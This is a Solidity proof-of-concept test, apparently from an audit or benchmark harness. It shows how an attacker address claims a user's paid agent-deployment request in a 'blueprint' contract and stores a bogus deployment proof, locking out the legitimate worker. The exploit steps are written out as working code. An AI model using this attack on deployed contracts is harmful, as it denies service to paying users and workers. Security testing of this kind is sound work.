// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L09_r1 is ExhibitHarness {
    address internal constant LEGIT_WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER = address(0xCAFE);

    function _setupToken() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createPaidRequest(bytes32 pid, string memory prop, string memory url)
        private
        returns (bytes32 reqId)
    {
        vm.prank(USER);
        reqId = blueprint.createAgentWithToken(pid, prop, address(0), url, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _setupToken();

        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Before probe: legit worker picks up a fresh request
        bytes32 pid1 = keccak256("project-one");
        bytes32 req1 = _createPaidRequest(pid1, "prop-one", "url-one");
        bytes memory pickup1 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid1, req1
        );
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), pickup1);
        assertTrue(okBefore, "before probe failed");

        // Attack on a second paid request
        bytes32 pid2 = keccak256("project-two");
        bytes32 req2 = _createPaidRequest(pid2, "prop-two", "url-two");

        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);
        blueprint.submitProofOfDeployment(pid2, req2, "bogus-proof-garbage");
        vm.stopPrank();

        assertEq(blueprint.getDeploymentProof(req2), "bogus-proof-garbage", "bogus proof not stored");

        // After probe: legit worker tries to pick up the fresh request2, now locked
        bytes memory pickup2 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid2, req2
        );
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), pickup2);
        assertFalse(okAfter, "after probe should revert");
    }
}
